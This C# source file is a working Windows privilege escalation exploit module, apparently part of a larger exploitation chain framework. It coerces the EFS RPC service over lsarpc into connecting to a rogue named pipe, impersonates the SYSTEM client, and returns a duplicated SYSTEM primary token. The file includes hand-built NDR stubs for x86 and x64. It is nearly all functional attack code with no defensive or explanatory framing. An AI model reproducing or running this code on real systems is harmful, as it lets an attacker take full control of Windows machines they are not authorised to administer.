using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Threading;

public sealed class NoOnePrivChain
{
    private const string ChainId = "priv.chain.efs";
    private ChainPipe _pipe;
    private Thread _trigger;
    private int _rpcStatus;
    private string _rpcError = "";

    public override bool Equals(object obj)
    {
        object[] context = obj as object[];
        if (context == null || context.Length == 0) return false;
        string action = context[0] as string;
        if (action == "info") return ChainProtocol.Info(obj, ChainId, 6002, 19041, "standard", 80, "efsrpc");
        if (action == "run") return ChainProtocol.Finish(obj, Run);
        if (action == "close")
        {
            Close();
            return true;
        }
        return false;
    }

    public override int GetHashCode()
    {
        return 0x45465331;
    }

    private ChainProtocol.RunResult Run(int timeoutMs, Dictionary<string, object> output)
    {
        Close();
        ChainProtocol.RunResult result = new ChainProtocol.RunResult();
        result.Technique = "efsrpc";
        if (!ChainNative.EnablePrivilege("SeImpersonatePrivilege"))
        {
            result.ErrorCode = "no_impersonation_privilege";
            result.ErrorMessage = "SeImpersonatePrivilege is unavailable";
            return result;
        }

        string token = Guid.NewGuid().ToString("N");
        string pipeName = @"\\.\pipe\" + token + @"\pipe\srvsvc";
        string rpcPath = @"\\localhost/PIPE/" + token + @"/\" + token + @"\" + token;
        _rpcStatus = 0;
        _rpcError = "";
        try
        {
            _pipe = new ChainPipe(pipeName, new string[0]);
            _pipe.BeginConnect();
            _trigger = new Thread(delegate(object state) { TriggerRpc(state); });
            _trigger.IsBackground = true;
            _trigger.Start(rpcPath);

            int connectTimeout = Math.Min(timeoutMs, 6000);
            bool connected = ChainProtocol.WaitForClient(_pipe, _trigger, connectTimeout, delegate { return !string.IsNullOrEmpty(_rpcError); });
            if (!connected)
            {
                Close();
                if (!string.IsNullOrEmpty(_rpcError))
                {
                    result.ErrorCode = "efsrpc_unavailable";
                    result.ErrorMessage = _rpcError;
                }
                else
                {
                    result.ErrorCode = "elevation_timeout";
                    result.ErrorMessage = "EFSRPC pipe connection timed out";
                }
                return result;
            }

            IntPtr primary = _pipe.ImpersonateAndDuplicatePrimary();
            Close();
            if (primary == IntPtr.Zero)
            {
                result.ErrorCode = "no_impersonation_privilege";
                result.ErrorMessage = "named pipe client impersonation failed";
                return result;
            }
            string sid;
            if (!ChainNative.IsSystemPrimaryToken(primary, out sid))
            {
                ChainNative.CloseHandle(primary);
                result.ErrorCode = "token_stale";
                result.ErrorMessage = "impersonated token is not a SYSTEM primary token";
                return result;
            }
            result.Token = primary;
            result.Identity = "NT AUTHORITY\\SYSTEM";
            return result;
        }
        catch (Exception ex)
        {
            Close();
            result.ErrorCode = "efsrpc_unavailable";
            result.ErrorMessage = ex.Message;
            return result;
        }
    }

    private void TriggerRpc(object state)
    {
        string path = state as string;
        EfsRpc rpc = null;
        try
        {
            rpc = new EfsRpc(false);
            _rpcStatus = rpc.EncryptFile(path);
            if (_rpcStatus != 0)
            {
                rpc.Dispose();
                rpc = new EfsRpc(true);
                _rpcStatus = rpc.OpenFileRaw(path);
            }
            if (_rpcStatus != 0) _rpcError = "EFSRPC status " + _rpcStatus;
        }
        catch (Exception ex)
        {
            _rpcError = ex.Message;
        }
        finally
        {
            if (rpc != null) rpc.Dispose();
        }
    }

    private void Close()
    {
        if (_pipe != null)
        {
            _pipe.Dispose();
            _pipe = null;
        }
        ChainProtocol.TryJoin(_trigger, 800);
        _trigger = null;
    }
}

internal sealed class EfsRpc : ChainRpcStub
{
    private static readonly byte[] EncryptX86 = new byte[] { 0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x04,0x00,0x0c,0x00,0x32,0x00,0x00,0x00,0x00,0x00,0x08,0x00,0x46,0x02,0x08,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x0b,0x01,0x04,0x00,0x0c,0x00,0x70,0x00,0x08,0x00,0x08,0x00 };
    private static readonly byte[] EncryptX64 = new byte[] { 0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x04,0x00,0x18,0x00,0x32,0x00,0x00,0x00,0x00,0x00,0x08,0x00,0x46,0x02,0x0a,0x41,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x0b,0x01,0x08,0x00,0x0c,0x00,0x70,0x00,0x10,0x00,0x08,0x00 };
    private static readonly byte[] OpenX86 = new byte[] { 0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x00,0x00,0x14,0x00,0x32,0x00,0x00,0x00,0x08,0x00,0x40,0x00,0x46,0x04,0x08,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x01,0x04,0x00,0x06,0x00,0x0b,0x01,0x08,0x00,0x0c,0x00,0x48,0x00,0x0c,0x00,0x08,0x00,0x70,0x00,0x10,0x00,0x08,0x00,0x00,0x00 };
    private static readonly byte[] OpenX64 = new byte[] { 0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x00,0x00,0x28,0x00,0x32,0x00,0x00,0x00,0x08,0x00,0x40,0x00,0x46,0x04,0x0a,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x01,0x08,0x00,0x06,0x00,0x0b,0x01,0x10,0x00,0x0c,0x00,0x48,0x00,0x18,0x00,0x08,0x00,0x70,0x00,0x20,0x00,0x08,0x00,0x00,0x00 };
    private static readonly byte[] TypeFormat = new byte[] { 0x00,0x00,0x00,0x00,0x11,0x04,0x02,0x00,0x30,0xa0,0x00,0x00,0x11,0x08,0x25,0x5c,0x00,0x00 };

    [DllImport("rpcrt4.dll", EntryPoint = "NdrClientCall2", CallingConvention = CallingConvention.Cdecl, CharSet = CharSet.Unicode)]
    private static extern IntPtr EncryptX64Call(IntPtr stub, IntPtr format, IntPtr binding, string fileName);

    [DllImport("rpcrt4.dll", EntryPoint = "NdrClientCall2", CallingConvention = CallingConvention.Cdecl, CharSet = CharSet.Unicode)]
    private static extern IntPtr OpenX64Call(IntPtr stub, IntPtr format, IntPtr binding, out IntPtr context, string fileName, int flags);

    internal EfsRpc(bool openFileRaw)
        : base(new Guid("c681d488-d850-11d0-8c52-00c04fd90f7e"), SelectFormat(openFileRaw), TypeFormat, @"\pipe\lsarpc", false, true, false, 3000)
    {
    }

    internal int EncryptFile(string fileName)
    {
        IntPtr binding;
        int error;
        if (!TryBind(out binding, out error)) return error;
        IntPtr name = IntPtr.Zero;
        try
        {
            if (IntPtr.Size == 8)
            {
                return (int)EncryptX64Call(Stub, ProcFormat(2), binding, fileName).ToInt64();
            }
            name = Marshal.StringToHGlobalUni(fileName);
            return (int)CallX86(2, binding, name).ToInt64();
        }
        catch (SEHException)
        {
            return Marshal.GetExceptionCode();
        }
        finally
        {
            if (name != IntPtr.Zero) Marshal.FreeHGlobal(name);
            FreeBinding(ref binding);
        }
    }

    internal int OpenFileRaw(string fileName)
    {
        IntPtr binding;
        int error;
        if (!TryBind(out binding, out error)) return error;
        IntPtr name = IntPtr.Zero;
        IntPtr contextSlot = IntPtr.Zero;
        try
        {
            if (IntPtr.Size == 8)
            {
                IntPtr context;
                return (int)OpenX64Call(Stub, ProcFormat(2), binding, out context, fileName, 0).ToInt64();
            }
            name = Marshal.StringToHGlobalUni(fileName);
            contextSlot = Marshal.AllocHGlobal(IntPtr.Size);
            Marshal.WriteIntPtr(contextSlot, IntPtr.Zero);
            return (int)CallX86(2, binding, contextSlot, name, IntPtr.Zero).ToInt64();
        }
        catch (SEHException)
        {
            return Marshal.GetExceptionCode();
        }
        finally
        {
            if (contextSlot != IntPtr.Zero) Marshal.FreeHGlobal(contextSlot);
            if (name != IntPtr.Zero) Marshal.FreeHGlobal(name);
            FreeBinding(ref binding);
        }
    }

    private static byte[] SelectFormat(bool openFileRaw)
    {
        if (IntPtr.Size == 8) return openFileRaw ? OpenX64 : EncryptX64;
        return openFileRaw ? OpenX86 : EncryptX86;
    }

}
